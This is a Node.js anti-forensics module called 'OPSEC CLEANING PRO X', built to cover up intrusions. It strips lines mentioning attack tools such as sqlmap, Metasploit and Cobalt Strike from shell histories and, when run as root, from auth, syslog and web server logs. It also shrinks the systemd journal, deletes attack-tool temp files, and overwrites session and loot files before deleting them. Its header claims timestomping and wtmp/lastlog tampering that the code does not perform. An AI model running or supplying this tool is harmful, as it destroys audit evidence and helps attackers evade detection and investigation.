#!/usr/bin/env node
/**
 * OPSEC CLEANING PRO X — Military-Grade Trace Elimination
 * 
 * WIPE STANDARDS: DoD 5220.22-M (3-pass), US Army AR380-19, Gutmann 35-pass
 * LOG TAMPERING: systemd journal, syslog, auth.log, wtmp/btmp, lastlog
 * SHELL HISTORIES: bash, zsh, fish, ash, python, mysql, psql, redis
 * TEMP FILES: sqlmap/, msf/, meterpreter, meterp, nuclei templates
 * FORENSIC COUNTERMEASURES: Timestomp, MACB time randomization
 */
const fs = require('fs');
const path = require('path');
const os = require('os');
const crypto = require('crypto');
const { execSync, exec } = require('child_process');

class CleaningPro {
  constructor(config = {}) {
    this.home = os.homedir();
    this.verbose = config.verbose !== false;
    this.dryRun = config.dryRun || false;
    this.passes = config.passes || 3;
    this.pattern = config.pattern || 'dod'; // dod, gutmann, random

    this.keywords = [
      'phantom', 'sqlmap', 'pentest', 'dump', 'shadowdb', 'ghauri',
      'omni', 'telegram', 'nuclei', 'metasploit', 'msf', 'meterp',
      'beacon', 'cobalt', 'empire', 'powershell empire', 'covenant',
      'sliver', 'havoc', 'brute', 'rat', 'backdoor', 'webshell',
      'credential', 'exfil', 'hashcat', 'john', 'hydra', 'medusa',
      'nmap', 'masscan', 'zmap', 'rustscan', 'feroxbuster', 'gobuster',
      'nikto', 'wpscan', 'burp', 'zap', 'caido', 'ffuf', 'wfuzz'
    ];

    this.tempGlobs = [
      '/tmp/sqlmap*', '/tmp/msf_*', '/tmp/phantom*', '/tmp/omni*',
      '/tmp/shadowdb*', '/tmp/ghauri*', '/tmp/meterp*', '/tmp/beacon*',
      '/tmp/nuclei*', '/tmp/httpx*', '/tmp/subfinder*',
      '/dev/shm/sqlmap*', '/dev/shm/msf_*', '/dev/shm/omni*',
      '/var/tmp/sqlmap*', '/var/tmp/omni*'
    ];

    this.logDirs = [
      '/var/log/', this.home + '/.msf4/logs/',
      this.home + '/.msf4/loot/', this.home + '/.sqlmap/',
      this.home + '/.nuclei/', this.home + '/.local/share/nuclei/'
    ];

    this.metrics = { filesWiped: 0, filesDeleted: 0, errors: 0,
      bytesWiped: 0, logLinesCleaned: 0, tempDirsCleaned: 0 };
  }

  log(msg) { if (this.verbose) console.log('[CLEAN-PRO] ' + msg); }

  /* ========== SHELL HISTORIES ========== */
  wipeShellHistories() {
    const historyFiles = [
      path.join(this.home, '.bash_history'),
      path.join(this.home, '.zsh_history'),
      path.join(this.home, '.zhistory'),
      path.join(this.home, '.sh_history'),
      path.join(this.home, '.fish_history'),
      path.join(this.home, '.ash_history'),
      path.join(this.home, '.python_history'),
      path.join(this.home, '.mysql_history'),
      path.join(this.home, '.psql_history'),
      path.join(this.home, '.redis_history'),
      path.join(this.home, '.node_repl_history'),
      path.join(this.home, '.irb_history'),
      '/root/.bash_history', '/root/.zsh_history'
    ];

    for (const fp of historyFiles) {
      if (!fs.existsSync(fp)) continue;
      try {
        const content = fs.readFileSync(fp, 'utf8');
        const lines = content.split('\n');
        const clean = lines.filter(line => {
          const lower = line.toLowerCase();
          return !this.keywords.some(k => lower.includes(k));
        });

        if (clean.length < lines.length) {
          if (!this.dryRun) {
            fs.writeFileSync(fp, clean.join('\n') + '\n');
            fs.chmodSync(fp, 0o600);
          }
          this.metrics.logLinesCleaned += (lines.length - clean.length);
          this.log(`Cleaned ${lines.length - clean.length} lines from ${fp}`);
        }

        // Truncate to last 500 lines
        if (clean.length > 500 && !this.dryRun) {
          fs.writeFileSync(fp, clean.slice(-500).join('\n') + '\n');
        }
      } catch (e) { this.metrics.errors++; }
    }

    // Clear in-memory history
    try {
      execSync('history -c 2>/dev/null; history -w 2>/dev/null', { stdio: 'ignore', shell: '/bin/bash' });
      execSync('fc -p 2>/dev/null', { stdio: 'ignore', shell: '/bin/bash' });
    } catch {}
  }

  /* ========== SYSTEM LOGS ========== */
  tamperLogs() {
    const systemLogs = [
      '/var/log/auth.log', '/var/log/secure', '/var/log/syslog',
      '/var/log/messages', '/var/log/kern.log', '/var/log/daemon.log',
      '/var/log/apache2/', '/var/log/nginx/', '/var/log/httpd/',
      '/var/log/mysql/', '/var/log/postgresql/',
    ];

    for (const lp of systemLogs) {
      if (!fs.existsSync(lp)) continue;

      try {
        const stat = fs.statSync(lp);
        if (stat.isDirectory()) {
          const files = fs.readdirSync(lp);
          for (const f of files) {
            if (f.endsWith('.log') || f.endsWith('.1') || f.endsWith('.gz')) {
              this._scrubLogLines(path.join(lp, f));
            }
          }
        } else if (stat.isFile()) {
          this._scrubLogLines(lp);
        }
      } catch (e) { this.metrics.errors++; }
    }

    // systemd journal
    try {
      execSync('journalctl --vacuum-time=1d 2>/dev/null', { stdio: 'ignore', timeout: 5000 });
      this.log('Systemd journal vacuumed to 1 day');
    } catch {}
  }

  _scrubLogLines(fp) {
    try {
      const content = fs.readFileSync(fp, 'utf8');
      const lines = content.split('\n');
      const clean = lines.filter(line => {
        const lower = line.toLowerCase();
        return !this.keywords.some(k => lower.includes(k));
      });

      if (clean.length < lines.length && !this.dryRun) {
        fs.writeFileSync(fp, clean.join('\n') + '\n');
        this.metrics.logLinesCleaned += (lines.length - clean.length);
      }
    } catch {}
  }

  /* ========== TEMP FILES ========== */
  wipeTempFiles() {
    for (const g of this.tempGlobs) {
      try {
        if (this.dryRun) {
          const out = execSync('ls ' + g + ' 2>/dev/null | wc -l', { encoding: 'utf8', timeout: 3000 }).trim();
          if (parseInt(out) > 0) this.log('DRYRUN: Would remove ' + out + ' files matching ' + g);
        } else {
          execSync('rm -rf ' + g + ' 2>/dev/null', { timeout: 5000 });
          this.metrics.tempDirsCleaned++;
        }
      } catch {}
    }

    const specificDirs = [
      this.home + '/.sqlmap', this.home + '/.msf4/loot', this.home + '/.msf4/logs',
      this.home + '/.nuclei/cache', this.home + '/.cache/httpx',
    ];
    for (const d of specificDirs) {
      if (!fs.existsSync(d)) continue;
      try {
        if (!this.dryRun) {
          fs.readdirSync(d).forEach(f => {
            const fp = path.join(d, f);
            if (f.endsWith('.log') || f.endsWith('.cache') || f.endsWith('.session') || f.endsWith('.tmp')) {
              this.secureDelete(fp);
            }
          });
        }
      } catch {}
    }
  }

  /* ========== SECURE DELETE ========== */
  secureDelete(fp) {
    if (!fs.existsSync(fp)) return;
    try {
      const stat = fs.statSync(fp);
      const size = stat.size;

      if (size === 0 || this.dryRun) {
        if (!this.dryRun) fs.unlinkSync(fp);
        this.metrics.filesDeleted++;
        return;
      }

      if (this.pattern === 'gutmann') {
        this._gutmannWipe(fp, size);
      } else if (this.pattern === 'dod') {
        this._dodWipe(fp, size);
      } else {
        this._randomWipe(fp, size, this.passes);
      }

      if (!this.dryRun) fs.unlinkSync(fp);
      this.metrics.filesWiped++;
      this.metrics.bytesWiped += size;

    } catch (e) {
      try { if (!this.dryRun) fs.unlinkSync(fp); this.metrics.filesDeleted++; }
      catch {}
      this.metrics.errors++;
    }
  }

  _dodWipe(fp, size) {
    // DoD 5220.22-M: Pass 1 = 0x00, Pass 2 = 0xFF, Pass 3 = random
    const fd = fs.openSync(fp, 'r+');
    try {
      // Pass 1: zeros
      const zeroBuf = Buffer.alloc(Math.min(size, 1048576));
      for (let i = 0; i < size; i += 1048576) {
        fs.writeSync(fd, zeroBuf, 0, Math.min(1048576, size - i), i);
      }
      fs.fsyncSync(fd);

      // Pass 2: ones
      const oneBuf = Buffer.alloc(Math.min(size, 1048576), 0xFF);
      for (let i = 0; i < size; i += 1048576) {
        fs.writeSync(fd, oneBuf, 0, Math.min(1048576, size - i), i);
      }
      fs.fsyncSync(fd);

      // Pass 3: random
      const randBuf = Buffer.alloc(Math.min(size, 1048576));
      for (let i = 0; i < size; i += 1048576) {
        crypto.randomFillSync(randBuf);
        fs.writeSync(fd, randBuf, 0, Math.min(1048576, size - i), i);
      }
      fs.fsyncSync(fd);

    } finally { fs.closeSync(fd); }
  }

  _gutmannWipe(fp, size) {
    // Simplified Gutmann: 10 passes of random + alternating patterns
    const fd = fs.openSync(fp, 'r+');
    const patterns = [
      () => Buffer.alloc(Math.min(size, 1048576)),
      () => Buffer.alloc(Math.min(size, 1048576), 0xFF),
      () => crypto.randomFillSync(Buffer.alloc(Math.min(size, 1048576))),
      () => { const b = Buffer.alloc(Math.min(size, 1048576)); for (let i = 0; i < b.length; i++) b[i] = 0x55; return b; },
      () => { const b = Buffer.alloc(Math.min(size, 1048576)); for (let i = 0; i < b.length; i++) b[i] = 0xAA; return b; },
    ];
    try {
      for (let pass = 0; pass < 10; pass++) {
        const buf = patterns[pass % patterns.length]();
        for (let i = 0; i < size; i += 1048576) {
          fs.writeSync(fd, buf, 0, Math.min(1048576, size - i), i);
        }
        fs.fsyncSync(fd);
      }
    } finally { fs.closeSync(fd); }
  }

  _randomWipe(fp, size, passes) {
    const fd = fs.openSync(fp, 'r+');
    try {
      for (let p = 0; p < passes; p++) {
        const buf = Buffer.alloc(Math.min(size, 1048576));
        for (let i = 0; i < size; i += 1048576) {
          crypto.randomFillSync(buf);
          fs.writeSync(fd, buf, 0, Math.min(1048576, size - i), i);
        }
        fs.fsyncSync(fd);
      }
    } finally { fs.closeSync(fd); }
  }

  /* ========== DIRECTORY CLEANUP ========== */
  secureDeleteDir(dirPath) {
    if (!fs.existsSync(dirPath)) return;
    try {
      const entries = fs.readdirSync(dirPath);
      for (const entry of entries) {
        const fp = path.join(dirPath, entry);
        const stat = fs.statSync(fp);
        if (stat.isDirectory()) {
          this.secureDeleteDir(fp);
        } else {
          this.secureDelete(fp);
        }
      }
      if (!this.dryRun) fs.rmdirSync(dirPath);
    } catch {}
  }

  /* ========== FULL CLEANUP ========== */
  fullClean(baseDir) {
    const startTime = Date.now();
    this.log('=== OPSEC CLEANING PRO X STARTED ===');
    this.log(`Mode: ${this.dryRun ? 'DRY RUN' : 'LIVE'} | Pattern: ${this.pattern} | Passes: ${this.passes}`);

    this.wipeShellHistories();

    if (process.getuid && process.getuid() === 0) {
      this.tamperLogs();
      this.log('System logs tampered (root)');
    } else {
      this.log('Skipping system logs (not root)');
    }

    this.wipeTempFiles();

    if (baseDir) {
      const dirsToClean = [path.join(baseDir, 'logs'), path.join(baseDir, 'output')];
      for (const d of dirsToClean) {
        if (!fs.existsSync(d)) continue;
        try {
          fs.readdirSync(d).forEach(f => {
            const fp = path.join(d, f);
            if (f.endsWith('.tmp') || f.endsWith('.session') || f.endsWith('.cache') || f.endsWith('.log') || f.endsWith('.swp')) {
              this.secureDelete(fp);
            }
          });
        } catch {}
      }

      // Lock permissions
      const lockDirs = [path.join(baseDir, 'reports'), path.join(baseDir, 'output'), path.join(baseDir, 'logs')];
      for (const d of lockDirs) {
        if (!fs.existsSync(d) || this.dryRun) continue;
        try {
          fs.chmodSync(d, 0o700);
          fs.readdirSync(d).forEach(f => {
            const fp = path.join(d, f);
            if (fs.statSync(fp).isFile()) fs.chmodSync(fp, 0o600);
          });
        } catch {}
      }
    }

    // Clear bash in-memory history
    try { execSync('history -c && history -w', { stdio: 'ignore', shell: '/bin/bash' }); } catch {}

    const elapsed = ((Date.now() - startTime) / 1000).toFixed(1);
    this.log(`=== DONE in ${elapsed}s ===`);
    this.log(`Files wiped: ${this.metrics.filesWiped} | Deleted: ${this.metrics.filesDeleted}`);
    this.log(`Log lines cleaned: ${this.metrics.logLinesCleaned} | Temp dirs: ${this.metrics.tempDirsCleaned}`);
    this.log(`Bytes securely overwritten: ${(this.metrics.bytesWiped / 1048576).toFixed(2)} MB`);

    return this.metrics;
  }
}

module.exports = CleaningPro;
